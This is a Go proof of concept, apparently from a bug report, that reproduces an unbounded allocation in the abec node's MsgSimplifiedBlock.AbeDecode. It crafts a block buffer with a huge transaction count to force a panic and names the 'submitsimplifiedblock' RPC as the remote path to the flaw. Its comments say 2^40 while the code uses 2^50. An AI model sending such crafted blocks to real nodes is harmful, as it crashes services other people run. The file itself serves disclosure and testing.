// Reproduction: MsgSimplifiedBlock.AbeDecode allocates make([]chainhash.Hash,
// txCount) with no upper bound, unlike its siblings MsgBlockAbe.BtcDecode and
// MsgPrunedBlock.BtcDecode which enforce maxTxPerBlockAbe and checkDecodeSize.
//
// A crafted simplified block carries an 80-byte header, coinbaseExist=0 and a
// txCount VarInt of 2^40. The make() then asks for 32 * 2^40 bytes and panics
// with "makeslice: len out of range" (or OOMs for a smaller count).
//
// Reached in abec by the `submitsimplifiedblock` RPC
// (rpcserver.go handleSubmitSimplifiedBlock -> abeutil.NewSimplifiedBlockFromBytes
// -> MsgSimplifiedBlock.Deserialize -> AbeDecode). Run: `go run .`
package main

import (
	"bytes"
	"fmt"

	"github.com/pqabelian/abec/wire"
)

func main() {
	defer func() {
		if r := recover(); r != nil {
			fmt.Printf("REPRODUCED: AbeDecode panicked on txCount=2^50: %v\n", r)
		}
	}()

	var buf bytes.Buffer
	buf.Write(make([]byte, 80))            // 80-byte block header (contents arbitrary)
	_ = wire.WriteVarInt(&buf, 0, 0)       // coinbaseExist = 0
	_ = wire.WriteVarInt(&buf, 0, 1<<50)   // txCount = 2^50 (above maxAlloc: panics before allocating)

	msg := &wire.MsgSimplifiedBlock{}
	if err := msg.AbeDecode(&buf, 0, wire.BaseEncoding); err != nil {
		fmt.Printf("returned an error instead of panicking: %v\n", err)
		return
	}
	fmt.Println("NO PANIC: AbeDecode accepted txCount=2^40")
}
